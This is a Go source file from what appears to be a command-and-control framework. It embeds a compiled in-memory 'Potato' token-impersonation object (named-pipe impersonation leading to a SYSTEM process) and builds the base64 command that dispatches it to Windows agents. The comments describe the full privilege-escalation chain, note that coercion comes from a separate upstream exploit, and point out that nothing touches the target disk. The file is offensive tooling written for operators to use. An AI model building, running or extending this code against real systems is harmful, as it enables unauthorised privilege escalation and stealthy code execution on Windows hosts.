// Package potatobof ships the prebuilt Windows "Potato" named-pipe impersonation
// BOF and the helper to dispatch it to a peer. The object is compiled from
// bof-src/potato/ (see that directory's build.sh) and embedded here so the
// controller can hand a Windows rascal the impersonation half of a Potato chain
// that runs entirely in memory — no object touches the target disk.
//
// WHAT THIS IS. Every modern Potato (PrintSpoofer, SweetPotato, GodPotato,
// RoguePotato, JuicyPotato) is two halves: (1) COERCION — force a SYSTEM service
// to authenticate to a named pipe you own; (2) IMPERSONATION — accept that
// connection, ImpersonateNamedPipeClient(), duplicate the token to a primary
// token and start a process with it. This BOF implements HALF (2) ONLY.
//
// WHAT THIS IS NOT. It contains NO coercer: no spoolss RPC, no DCOM, no EFSRPC.
// That is a deliberate, documented scope decision (mirrored in the command help
// and docs/wiki): the coercion arguments/structs are the part that cannot be
// validated off Windows, and shipping a coercer that "looks right" and silently
// does nothing is exactly the failure mode this repository treats as a bug
// (pitfall 15). Coercion comes from an operator-supplied, separately validated
// primitive (an upstream PrintSpoofer/GodPotato/… binary or BOF, or any local
// SYSTEM service you can make connect to the pipe) — see the armory reference
// catalog. The `selftest` mode exercises the impersonation half end-to-end on a
// real Windows host with no exploit and no privilege change, so the mechanism is
// proven before you rely on it.
//
// Windows-x64 only: ConnectNamedPipe / ImpersonateNamedPipeClient /
// DuplicateTokenEx / CreateProcessWithTokenW have no portable equivalent.
// Object() returns an error on any other target.
package potatobof

import (
	"embed"
	"encoding/base64"
	"fmt"

	"internal/sync-mesh/pkg/bof"
)

//go:embed objs/potato.coff.x64.o
var objFS embed.FS

// Modes the BOF understands.
const (
	// ModeSelfTest creates a pipe, connects a client from the BOF's own process,
	// impersonates it and reports the resulting token identity — proving
	// ConnectNamedPipe -> ImpersonateNamedPipeClient -> DuplicateTokenEx ->
	// CreateProcessWithTokenW on the host without any privilege change.
	ModeSelfTest = "selftest"
	// ModeImpersonate owns a named pipe and waits (bounded) for an EXTERNAL
	// client to connect, then impersonates it. The client is produced by an
	// out-of-band coercion; this BOF does not coerce.
	ModeImpersonate = "impersonate"
)

// Object returns the embedded BOF object for the given target OS/arch. The
// Potato impersonation half is Windows-x64 only; every other target is an
// explicit, honest error rather than a silent no-op.
func Object(os, arch string) ([]byte, error) {
	switch os {
	case "windows", "win":
		switch arch {
		case "", "x64", "amd64", "x86_64":
			data, err := objFS.ReadFile("objs/potato.coff.x64.o")
			if err != nil {
				return nil, fmt.Errorf("potatobof: embedded object missing: %w", err)
			}
			return data, nil
		default:
			return nil, fmt.Errorf("potatobof: unsupported arch %q (Windows x64 only)", arch)
		}
	default:
		return nil, fmt.Errorf("potatobof: unsupported OS %q — the Potato impersonation BOF is Windows x64 (named pipes + token impersonation); no equivalent on this target", os)
	}
}

// BuildPayload returns the full `bof <base64_obj> go <base64_args>` command
// string to send to a Windows rascal.
//
//	mode   ModeSelfTest or ModeImpersonate.
//	pipe   pipe name for ModeImpersonate (bare, or fully-qualified
//	       `\\.\pipe\<name>`); ignored by ModeSelfTest, which generates a random
//	       name so two runs never collide.
//	cmd    command line to start UNDER the impersonated token; "" reports the
//	       token identity only and starts nothing.
//	timeout seconds to wait for a client to connect (<=0 => 30; the BOF clamps
//	       to [5,300] so it can never hold the loader's single slot forever).
//
// Args are packed in the loader's Beacon format in the exact order the BOF's
// go() reads them: mode(string), pipe(string), cmd(string), timeout(int).
func BuildPayload(os, arch, mode, pipe, cmd string, timeout int) (string, error) {
	obj, err := Object(os, arch)
	if err != nil {
		return "", err
	}
	if mode != ModeSelfTest && mode != ModeImpersonate {
		return "", fmt.Errorf("potatobof: unknown mode %q (want %q or %q)", mode, ModeSelfTest, ModeImpersonate)
	}
	args := Args(mode, pipe, cmd, timeout)
	return "bof " + base64.StdEncoding.EncodeToString(obj) + " go " +
		base64.StdEncoding.EncodeToString(args), nil
}

// Args packs the BOF's go() arguments in the exact order the C reads them
// (mode, pipe, cmd, timeout). It is the single place the arg layout lives, so a
// caller that runs the object directly (via bof.RunNamed rather than a `bof …`
// command string) cannot drift from BuildPayload.
func Args(mode, pipe, cmd string, timeout int) []byte {
	return bof.PackArgs(mode, pipe, cmd, int32(timeout))
}
